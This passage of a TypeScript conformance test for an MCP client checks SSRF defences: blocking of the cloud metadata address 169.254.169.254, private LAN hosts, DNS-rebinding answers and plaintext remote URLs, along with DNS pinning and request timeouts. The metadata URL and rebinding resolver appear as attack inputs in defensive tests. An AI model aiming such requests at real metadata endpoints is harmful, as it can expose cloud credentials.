    const auth = await rejectsWith(new McpClientSession({ transport: new HttpTransport({ url: `http://127.0.0.1:${(raw401.address() as any).port}/mcp` }), requestTimeoutMs: 2000 }).connect());
    check('C13 HTTP 401 -> MCP_AUTH_REQUIRED (OAuth deferred, honest state)', auth.code === 'MCP_AUTH_REQUIRED', auth.message.slice(0, 100));

    // ── C12: destination policy (no socket is opened for a refused destination) ───────────────────────
    const standardEnv = { SOLOMON_ALLOW_EXTERNAL_NETWORK: '1', SOLOMON_MODE: 'local', SOLOMON_APPROVED_OUTBOUND_CHANNELS: 'mcp' } as NodeJS.ProcessEnv;
    const meta = await rejectsWith(assertMcpHttpDestinationAllowed('https://169.254.169.254/latest/meta-data', { env: standardEnv, resolver: async () => [{ address: '93.184.216.34', family: 4 }] }));
    check('C12a 169.254.169.254 (cloud metadata) is MCP_POLICY_BLOCKED', meta.code === 'MCP_POLICY_BLOCKED', meta.message.slice(0, 120));
    const lan = await rejectsWith(assertMcpHttpDestinationAllowed('https://10.0.0.5/mcp', { env: standardEnv }));
    check('C12b a private LAN literal is MCP_POLICY_BLOCKED', lan.code === 'MCP_POLICY_BLOCKED');
    const rebinding = await rejectsWith(assertMcpHttpDestinationAllowed('https://mcp.example.com/mcp', { env: standardEnv, resolver: async () => [{ address: '127.0.0.1', family: 4 }] }));
    check('C12c a public name that resolves to a private address is MCP_POLICY_BLOCKED', rebinding.code === 'MCP_POLICY_BLOCKED', rebinding.message.slice(0, 120));
    const offline = await rejectsWith(assertMcpHttpDestinationAllowed('https://mcp.example.com/mcp', { env: { SOLOMON_OFFLINE: '1' } as NodeJS.ProcessEnv, resolver: async () => [{ address: '93.184.216.34', family: 4 }] }));
    check('C12d OFFLINE blocks a remote MCP URL', offline.code === 'MCP_POLICY_BLOCKED' && /offline/i.test(offline.message), offline.message.slice(0, 120));
    const loopback = await rejectsWith(assertMcpHttpDestinationAllowed('http://127.0.0.1:4555/mcp', { env: { SOLOMON_OFFLINE: '1' } as NodeJS.ProcessEnv }));
    check('C12e OFFLINE still allows a loopback MCP server', loopback.code === null);
    const plaintext = await rejectsWith(assertMcpHttpDestinationAllowed('http://mcp.example.com/mcp', { env: standardEnv, resolver: async () => [{ address: '93.184.216.34', family: 4 }] }));
    check('C12f a remote plaintext http:// MCP URL is refused (TLS required)', plaintext.code === 'MCP_POLICY_BLOCKED');

    // ── C15 (fixer round 1): DNS pinning — the transport resolves ONCE and never uses a later (rebound) answer ──
    // C15a: the pinned client connects only to the pinned address; the hostname is never resolved (.invalid cannot be).
    const hostSeen: string[] = [];
    const pinProbe = createServer((req, res) => { hostSeen.push(String(req.headers.host)); res.writeHead(200, { 'content-type': 'text/plain' }); res.end('pinned-ok'); });
    await new Promise<void>((resolve) => pinProbe.listen(0, '127.0.0.1', resolve));
    cleanups.push(() => new Promise<void>((resolve) => pinProbe.close(() => resolve())));
    const probePort = (pinProbe.address() as any).port;
    const pinnedRes = await createPinnedFetch({ address: '127.0.0.1', family: 4 })(`http://mcp.rebind.invalid:${probePort}/x`, { method: 'GET' });
    check('C15a createPinnedFetch connects only to the pinned address (an unresolvable .invalid host is served; Host header keeps the real name)', pinnedRes.status === 200 && (await pinnedRes.text()) === 'pinned-ok' && hostSeen.at(-1) === `mcp.rebind.invalid:${probePort}`, hostSeen.join(','));
    // C15b-d: a hostname whose FIRST answer is public and every LATER answer is 169.254.169.254. The public
    // address is played by the local SDK fixture (the factory maps the pinned public address to it — RAW seam);
    // the assertion is that the resolver is consulted once and every request (POST/SSE, DELETE) uses that pin.
    let rebindLookups = 0;
    const rebindingResolver = async () => { rebindLookups += 1; return rebindLookups === 1 ? [{ address: '93.184.216.34', family: 4 }] : [{ address: '169.254.169.254', family: 4 }]; };
    const fixturePort = Number(new URL(stateful.url).port);
    const pinsHanded: string[] = [];
    let pinnedRequests = 0;
    const factory = (pinned: { address: string; family: number }) => {
      pinsHanded.push(pinned.address);
      const local = createPinnedFetch({ address: '127.0.0.1', family: 4 });
      return (async (input: any, init?: RequestInit) => {
        pinnedRequests += 1;
        const u = new URL(String(input instanceof URL ? input.href : input)); u.port = String(fixturePort);
        return local(u, init);
      }) as typeof fetch;
    };
    const rebindTransport = new HttpTransport({ url: 'http://mcp.rebind.test/mcp', destination: { channel: null, resolver: rebindingResolver }, pinnedFetchFactory: factory, listenForServerEvents: false });
    const rebindSession = new McpClientSession({ transport: rebindTransport, requestTimeoutMs: 5000 });
    let rebindOk = false; let rebindDetail = '';
    try {
      await rebindSession.connect();
      const l1 = await rebindSession.listTools();
      const l2 = await rebindSession.listTools(); // a later request: a re-resolving client would now get 169.254.169.254
      const echoed = await rebindSession.callTool('echo', { message: 'pinned' });
      rebindOk = l1.tools.length > 0 && l2.tools.length === l1.tools.length && JSON.stringify(echoed.raw).includes('pinned');
    } catch (error) { rebindDetail = error instanceof Error ? error.message : String(error); }
    const rebindSid = rebindTransport.diagnostics().sessionId;
    await rebindSession.close();
    check('C15b initialize + 2x tools/list + tools/call all succeed over the pin while the resolver now answers 169.254.169.254', rebindOk, rebindDetail.slice(0, 120));
    check('C15c the resolver was consulted exactly ONCE and only the screened public address was handed to the pinned client', rebindLookups === 1 && pinsHanded.length === 1 && pinsHanded[0] === '93.184.216.34' && pinnedRequests >= 4 && rebindTransport.pinned?.address === '93.184.216.34', `rebindLookups=${rebindLookups} pins=${pinsHanded.join(',')} requests=${pinnedRequests}`);
    check('C15d close() DELETE also went over the pin (the fixture saw it)', await waitFor(() => stateful.log.some((e: any) => e.http === 'DELETE' && e.sessionId === rebindSid)), String(rebindSid));
    const rescreen = await rejectsWith(new HttpTransport({ url: 'http://mcp.rebind.test/mcp', destination: { channel: null, resolver: rebindingResolver }, pinnedFetchFactory: factory }).start());
    check('C15e a NEW transport re-screens: the rebound private answer is MCP_POLICY_BLOCKED before any socket', rescreen.code === 'MCP_POLICY_BLOCKED' && pinsHanded.length === 1, rescreen.message.slice(0, 120));
    const hang = createServer(() => { /* never answers */ });
    await new Promise<void>((resolve) => hang.listen(0, '127.0.0.1', resolve));
    cleanups.push(() => new Promise<void>((resolve) => { (hang as any).closeAllConnections?.(); hang.close(() => resolve()); }));
    const hangPort = (hang.address() as any).port;
    const hangTransport = new HttpTransport({ url: 'https://mcp.hang.test/mcp', requestTimeoutMs: 300, destination: { channel: null, resolver: async () => [{ address: '93.184.216.34', family: 4 }] }, pinnedFetchFactory: () => { const local = createPinnedFetch({ address: '127.0.0.1', family: 4 }); return ((input: any, init?: RequestInit) => { const u = new URL(String(input instanceof URL ? input.href : input)); u.protocol = 'http:'; u.port = String(hangPort); return local(u, init); }) as typeof fetch; } });
    const pinTimeout = await rejectsWith(new McpClientSession({ transport: hangTransport, requestTimeoutMs: 2000 }).connect());
    check('C15f the pinned client honours the per-request AbortSignal timeout (MCP_TIMEOUT, no hang)', pinTimeout.code === 'MCP_TIMEOUT', `${pinTimeout.code}: ${pinTimeout.message.slice(0, 80)}`);
  } finally {
    for (const cleanup of cleanups.reverse()) { try { await cleanup(); } catch { /* ignore */ } }
  }

  const failed = results.filter((r) => !r.pass);
  console.log(`\nmcp-client-conformance: ${results.length - failed.length}/${results.length} PASS${failed.length ? ` — FAILED: ${failed.map((f) => f.name.split(' ')[0]).join(', ')}` : ''}`);
  process.exit(failed.length ? 1 : 0);
}

main().catch((error) => { console.error(error); process.exit(1); });
